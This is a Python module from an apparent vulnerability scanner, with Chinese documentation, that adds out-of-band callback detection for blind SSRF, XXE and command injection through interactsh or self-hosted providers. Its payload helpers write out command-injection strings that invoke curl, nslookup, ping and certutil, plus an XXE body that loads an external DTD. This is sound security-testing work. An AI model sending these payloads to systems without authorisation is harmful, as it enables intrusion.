"""OAST（带外应用安全测试）通道。

为什么需要它
------------
SSRF、盲 XXE、盲命令注入这三类问题，响应体里不会有任何回显——目标服务器
发出请求后，结果既不进响应也进不了日志。此前只能靠「响应里出现云元数据
特征」这类间接证据，覆盖不了内网可达型 SSRF；盲 XXE 和盲 RCE 干脆无法判定。

OAST 的做法是给目标一个只属于本次探测的域名，等目标自己来访问它。DNS 或
HTTP 记录一旦出现，就是无法辩驳的证据——那条记录不可能来自别的地方。

三个 provider
-------------
- ``NullProvider``（默认）：不启用。所有探测退回原有判据，行为与升级前一致。
- ``HttpJsonProvider``：自建服务。``GET {api}/records?domain={fqdn}`` 返回
  ``{"records": [{"name": "...", "type": "dns", "remote": "1.2.3.4"}]}``。
  有自有域名 + 泛解析时最可控，脚本见 ``scripts/oast_server.py``。
- ``InteractshProvider``：interactsh 协议，可直接用公开实例，无需自建。

配置（环境变量）
----------------
======================  ====================================================
``VS_OAST_PROVIDER``    ``null`` / ``httpjson`` / ``interactsh``，默认 ``null``
``VS_OAST_DOMAIN``      httpjson 必填，回连根域名，如 ``oast.example.com``
``VS_OAST_API``         httpjson 必填，查询接口基址，如 ``https://oast.example.com``
``VS_OAST_SERVER``      interactsh 实例域名，默认 ``oast.pro``
``VS_OAST_WAIT``        注入后等待回连的秒数，默认 12
======================  ====================================================

设计约束
--------
1. **默认关闭**。没有配 OAST 的环境里，``get_oast_session()`` 返回的会话
   ``enabled=False``，检测器必须走原有分支，不能因为拿不到回连就少报。
2. **一次扫描只轮询一次**。会话是扫描级单例，多个检测器并发调用 ``collect()``
   时共享同一个轮询任务，不会各等 12 秒。
3. **命中按 token 归属**。每个探测有自己的 token 和子域名，命中记录回到
   具体是哪一次注入，而不是「这个站有 SSRF」这种含糊结论。
"""

from __future__ import annotations

import asyncio
import base64
import json
import logging
import os
import secrets
import time
import uuid
from dataclasses import dataclass, field
from typing import Any, Protocol

logger = logging.getLogger("vuln_sentinel.plugins.oast")

#: 注入后等待回连的默认时长。太短会漏（目标可能排队异步处理），
#: 太长会把扫描拖成几分钟。12 秒是 interactsh 生态里常见的折中值。
DEFAULT_WAIT_SECONDS = 12.0

#: 轮询间隔。DNS 记录通常 1-3 秒内出现，2 秒一次够用。
POLL_INTERVAL_SECONDS = 2.0


@dataclass(frozen=True)
class OastHit:
    """一条回连记录。"""

    token: str
    protocol: str
    remote: str
    detail: str = ""

    def describe(self) -> str:
        where = f"来自 {self.remote}" if self.remote else "来源未知"
        return f"{self.protocol.upper()} 回连 {where}" + (f"（{self.detail}）" if self.detail else "")


@dataclass
class OastProbe:
    """一次具体的带外探测。"""

    token: str
    host: str
    kind: str
    target: str = ""
    meta: dict[str, Any] = field(default_factory=dict)
    created_at: float = field(default_factory=time.monotonic)

    @property
    def url(self) -> str:
        return f"http://{self.host}/"

    def url_with(self, path: str = "", scheme: str = "http") -> str:
        path = path.lstrip("/")
        return f"{scheme}://{self.host}/{path}"


class OastProvider(Protocol):
    """回连记录的来源。"""

    name: str
    enabled: bool

    async def open(self) -> None: ...

    async def close(self) -> None: ...

    async def records(self) -> list[OastHit]: ...


def _token_from_name(name: str, domain: str) -> str:
    """从回连记录里的完整域名取出本次探测的 token。

    形如 ``a1b2c3d4e5f6a7b8.c0ffee12.oast.pro`` → ``a1b2c3d4e5f6a7b8``。
    有些 provider 会把中间层省略成 ``a1b2c3d4e5f6a7b8c0ffee12.oast.pro``，
    这时取前 16 位（token 固定 16 位十六进制）。
    """
    name = (name or "").strip().lower().rstrip(".")
    if not name:
        return ""
    domain = (domain or "").strip().lower().rstrip(".")
    if domain and name.endswith("." + domain):
        name = name[: -(len(domain) + 1)]
    elif domain and name == domain:
        return ""
    labels = [p for p in name.split(".") if p]
    if not labels:
        return ""
    first = labels[0]
    if len(first) >= 16:
        return first[:16]
    return first


class NullProvider:
    """不启用 OAST。让调用方可以无分支地走同一套代码。"""

    name = "null"
    enabled = False

    async def open(self) -> None:
        return None

    async def close(self) -> None:
        return None

    async def records(self) -> list[OastHit]:
        return []


class HttpJsonProvider:
    """自建 OAST 服务。

    约定接口：``GET {api}/records?domain={root_domain}`` →
    ``{"records": [{"name": "abc.oast.example.com", "type": "dns",
    "remote": "203.0.113.9", "path": "/ssrf"}]}``

    只需要两件事就能跑起来：根域名的泛解析指向自己的服务器，以及一个
    返回上述 JSON 的 HTTP 端点。``scripts/oast_server.py`` 是可直接用的实现。
    """

    name = "httpjson"

    def __init__(self, api: str, domain: str, timeout: float = 8.0) -> None:
        self.api = api.rstrip("/")
        self.domain = domain.strip().lower().rstrip(".")
        self.timeout = timeout
        self.enabled = bool(self.api and self.domain)
        self._client: Any = None

    async def open(self) -> None:
        if not self.enabled:
            return
        import httpx

        self._client = httpx.AsyncClient(timeout=self.timeout)

    async def close(self) -> None:
        if self._client is not None:
            await self._client.aclose()
            self._client = None

    async def records(self) -> list[OastHit]:
        if not self.enabled or self._client is None:
            return []
        try:
            resp = await self._client.get(
                f"{self.api}/records", params={"domain": self.domain}
            )
            payload = resp.json()
        except Exception as exc:  # 网络抖动不该影响扫描结论
            logger.debug("OAST httpjson 轮询失败: %s", exc)
            return []

        hits: list[OastHit] = []
        for item in payload.get("records") or []:
            if not isinstance(item, dict):
                continue
            token = _token_from_name(str(item.get("name") or ""), self.domain)
            if not token:
                continue
            hits.append(
                OastHit(
                    token=token,
                    protocol=str(item.get("type") or "dns"),
                    remote=str(item.get("remote") or ""),
                    detail=str(item.get("path") or ""),
                )
            )
        return hits


class InteractshProvider:
    """interactsh 协议（公开实例无需自建）。

    注册时提交 RSA 公钥，实例用它对每条记录的 AES 密钥做 RSA-OAEP 加密，
    记录本体用 AES-256-GCM 加密。解密需要 ``cryptography``——项目已依赖它
    （bcrypt 的传递依赖不保证，故在 ``open()`` 里显式检查并降级）。
    """

    name = "interactsh"

    def __init__(self, server: str = "oast.pro", timeout: float = 10.0) -> None:
        self.server = server.strip().strip("/")
        if not self.server:
            self.server = "oast.pro"
        self.timeout = timeout
        self.enabled = True
        self._client: Any = None
        self._private_key: Any = None
        self._secret = str(uuid.uuid4())
        # correlation id 用 20 字符十六进制，正好是 interactsh 期望的长度
        self._correlation = secrets.token_hex(10)
        self._registered = False

    @property
    def domain(self) -> str:
        return f"{self._correlation}.{self.server}"

    async def open(self) -> None:
        import httpx

        try:
            from cryptography.hazmat.primitives import serialization
            from cryptography.hazmat.primitives.asymmetric import rsa
        except Exception as exc:
            logger.warning("OAST interactsh 需要 cryptography，已降级为不启用: %s", exc)
            self.enabled = False
            return

        self._private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        public_der = self._private_key.public_key().public_bytes(
            encoding=serialization.Encoding.DER,
            format=serialization.PublicFormat.SubjectPublicKeyInfo,
        )
        self._client = httpx.AsyncClient(timeout=self.timeout)
        try:
            resp = await self._client.post(
                f"https://{self.server}/register",
                json={
                    "public-key": base64.b64encode(public_der).decode(),
                    "secret-key": self._secret,
                    "correlation-id": self._correlation,
                },
            )
            if resp.status_code >= 300:
                logger.warning(
                    "OAST interactsh 注册失败 HTTP %s，已降级为不启用", resp.status_code
                )
                self.enabled = False
                await self.close()
                return
            self._registered = True
        except Exception as exc:
            logger.warning("OAST interactsh 注册失败，已降级为不启用: %s", exc)
            self.enabled = False
            await self.close()

    async def close(self) -> None:
        if self._client is not None:
            await self._client.aclose()
            self._client = None

    def _decrypt_records(self, aes_key_b64: str, items: list[str]) -> list[dict]:
        from cryptography.hazmat.primitives import hashes
        from cryptography.hazmat.primitives.asymmetric import padding
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM

        try:
            encrypted_key = base64.b64decode(aes_key_b64)
            raw_key = self._private_key.decrypt(
                encrypted_key,
                padding.OAEP(
                    mgf=padding.MGF1(algorithm=hashes.SHA256()),
                    algorithm=hashes.SHA256(),
                    label=None,
                ),
            )
            # interactsh 把 AES 密钥再 base64 编了一层
            key = base64.b64decode(raw_key)
        except Exception as exc:
            logger.debug("OAST interactsh 解 key 失败: %s", exc)
            return []

        out: list[dict] = []
        for item in items:
            try:
                raw = base64.b64decode(item)
                iv, ciphertext = raw[:16], raw[16:]
                plaintext = AESGCM(key).decrypt(iv, ciphertext, None)
                out.append(json.loads(plaintext.decode("utf-8", "replace")))
            except Exception as exc:
                logger.debug("OAST interactsh 解密单条记录失败: %s", exc)
                continue
        return out

    async def records(self) -> list[OastHit]:
        if not self.enabled or not self._registered or self._client is None:
            return []
        try:
            resp = await self._client.get(
                f"https://{self.server}/poll",
                params={"id": self._correlation, "secret": self._secret},
            )
            payload = resp.json()
        except Exception as exc:
            logger.debug("OAST interactsh 轮询失败: %s", exc)
            return []

        raw_items = payload.get("data") or []
        if not raw_items:
            return []
        decrypted = self._decrypt_records(str(payload.get("aes_key") or ""), raw_items)

        hits: list[OastHit] = []
        for item in decrypted:
            name = str(item.get("full-id") or item.get("unique-id") or "")
            token = _token_from_name(name, self.domain)
            if not token:
                continue
            protocol = str(item.get("protocol") or "dns")
            hits.append(
                OastHit(
                    token=token,
                    protocol=protocol,
                    remote=str(item.get("remote-address") or ""),
                    detail=str(item.get("request") or ""),
                )
            )
        return hits


def _provider_from_env() -> OastProvider:
    kind = (os.environ.get("VS_OAST_PROVIDER") or "null").strip().lower()
    if kind in ("httpjson", "http", "selfhosted"):
        api = os.environ.get("VS_OAST_API", "").strip()
        domain = os.environ.get("VS_OAST_DOMAIN", "").strip()
        if not api or not domain:
            logger.info(
                "VS_OAST_PROVIDER=httpjson 但缺少 VS_OAST_API / VS_OAST_DOMAIN，OAST 不启用"
            )
            return NullProvider()
        return HttpJsonProvider(api, domain)
    if kind == "interactsh":
        return InteractshProvider(os.environ.get("VS_OAST_SERVER", "oast.pro"))
    return NullProvider()


class OastSession:
    """一次扫描共享的带外通道。

    用法::

        session = get_oast_session()
        probe = session.new_probe("ssrf", target=url)
        await client.get(f"{url}?u={probe.url}")
        hits = (await session.collect()).get(probe.token, [])
        if hits:
            ...  # 确证
    """

    def __init__(
        self,
        provider: OastProvider,
        wait_seconds: float = DEFAULT_WAIT_SECONDS,
        poll_interval: float = POLL_INTERVAL_SECONDS,
    ) -> None:
        self.provider = provider
        self.wait_seconds = wait_seconds
        self.poll_interval = poll_interval
        self._probes: dict[str, OastProbe] = {}
        self._hits: dict[str, list[OastHit]] = {}
        self._task: asyncio.Task[dict[str, list[OastHit]]] | None = None
        self._opened = False

    @property
    def enabled(self) -> bool:
        return bool(self.provider.enabled)

    @property
    def probes(self) -> list[OastProbe]:
        return list(self._probes.values())

    def new_probe(self, kind: str, target: str = "", **meta: Any) -> OastProbe:
        """申请一个本次扫描专用的回连地址。"""
        token = secrets.token_hex(8)
        if isinstance(self.provider, InteractshProvider):
            host = f"{token}.{self.provider.domain}"
        elif isinstance(self.provider, HttpJsonProvider):
            host = f"{token}.{self.provider.domain}"
        else:
            # 未启用时给一个保留域名，调用方不应把它注入真实目标
            host = f"{token}.invalid"
        probe = OastProbe(token=token, host=host, kind=kind, target=target, meta=meta)
        self._probes[token] = probe
        return probe

    def hits_for(self, probe: OastProbe) -> list[OastHit]:
        return self._hits.get(probe.token, [])

    async def collect(self) -> dict[str, list[OastHit]]:
        """等回连并把命中按 token 归位。

        多个检测器并发调用时共享同一个轮询任务：第一次调用创建任务，
        后续调用 ``await`` 同一个 task，不会各等一遍。
        """
        if not self.enabled:
            return {}
        if not self._probes:
            return {}
        if self._task is None:
            self._task = asyncio.create_task(self._run())
        try:
            return await asyncio.shield(self._task)
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.debug("OAST collect 失败: %s", exc)
            return self._hits

    async def _run(self) -> dict[str, list[OastHit]]:
        started = time.monotonic()
        if not self._opened:
            await self.provider.open()
            self._opened = True
        if not self.provider.enabled:
            return {}
        try:
            deadline = started + self.wait_seconds
            while time.monotonic() < deadline:
                await asyncio.sleep(min(self.poll_interval, max(0.1, deadline - time.monotonic())))
                for hit in await self.provider.records():
                    self._hits.setdefault(hit.token, []).append(hit)
                if len(self._hits) >= len(self._probes):
                    break  # 全部都有回连，不用再等
            # 收尾再拉一次，抓最后一个间隔里到达的记录
            for hit in await self.provider.records():
                bucket = self._hits.setdefault(hit.token, [])
                if not any(h.protocol == hit.protocol and h.remote == hit.remote for h in bucket):
                    bucket.append(hit)
        finally:
            await self.provider.close()
            self._opened = False
        return self._hits

    async def close(self) -> None:
        if self._task is not None and not self._task.done():
            self._task.cancel()
        self._task = None
        if self._opened:
            await self.provider.close()
            self._opened = False


def payload_url_variants(probe: OastProbe) -> list[str]:
    """URL 型注入的几种常见写法。

    后端对参数的解析方式千差万别：有的只认完整 URL，有的接受协议相对地址，
    有的把裸域名拼上 http:// 再请求。三种都给，命中任意一种即成立。
    """
    return [
        probe.url,
        f"//{probe.host}/",
        probe.host,
    ]


def payload_command_variants(probe: OastProbe) -> list[str]:
    """命令注入的几种分隔符与带外命令。

    ``curl`` 覆盖装了 curl 的 Linux 镜像，``nslookup`` / ``ping`` 覆盖更精简的
    容器，Windows 目标走 ``certutil``。只要有一条命令被执行，DNS 就会打过来。
    """
    return [
        f"; curl -s http://{probe.host}/ci",
        f"| curl http://{probe.host}/ci",
        f"`curl http://{probe.host}/ci`",
        f"&& nslookup {probe.host}",
        f"; ping -c 1 {probe.host}",
        f"& certutil -urlcache -f http://{probe.host}/ci nul",
    ]


def payload_xxe_body(probe: OastProbe) -> tuple[str, str]:
    """盲 XXE 的请求体与 Content-Type。

    外部参数实体在解析阶段就会去取 DTD，因此即使响应不回显任何内容，
    服务器也已经替我们发出了请求——这是盲 XXE 唯一可靠的证据形态。
    """
    body = (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        f'<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://{probe.host}/xxe.dtd"> %remote;]>\n'
        "<root>test</root>"
    )
    return body, "application/xml"


def _session_wait_seconds() -> float:
    raw = os.environ.get("VS_OAST_WAIT", "").strip()
    if not raw:
        return DEFAULT_WAIT_SECONDS
    try:
        return max(2.0, min(120.0, float(raw)))
    except ValueError:
        return DEFAULT_WAIT_SECONDS


_session: OastSession | None = None


def get_oast_session() -> OastSession:
    """进程级单例。扫描入口应在开始前调用 ``reset_oast_session()``。"""
    global _session
    if _session is None:
        _session = OastSession(_provider_from_env(), wait_seconds=_session_wait_seconds())
    return _session


def reset_oast_session(enabled: bool = True) -> OastSession:
    """为一轮新扫描准备干净的会话（上一轮的 probe 与命中不能带过来）。

    ``enabled=False`` 用于 quick 档：那档承诺 1-2 秒出结果，等一个 12 秒的
    回连窗口会把预算撑爆，而 quick 本身也不发注入 payload。
    """
    global _session
    provider: OastProvider = _provider_from_env() if enabled else NullProvider()
    _session = OastSession(provider, wait_seconds=_session_wait_seconds())
    return _session


def oast_enabled() -> bool:
    return get_oast_session().enabled


__all__ = [
    "OastHit",
    "OastProbe",
    "OastProvider",
    "OastSession",
    "NullProvider",
    "HttpJsonProvider",
    "InteractshProvider",
    "get_oast_session",
    "reset_oast_session",
    "oast_enabled",
    "payload_url_variants",
    "payload_command_variants",
    "payload_xxe_body",
]
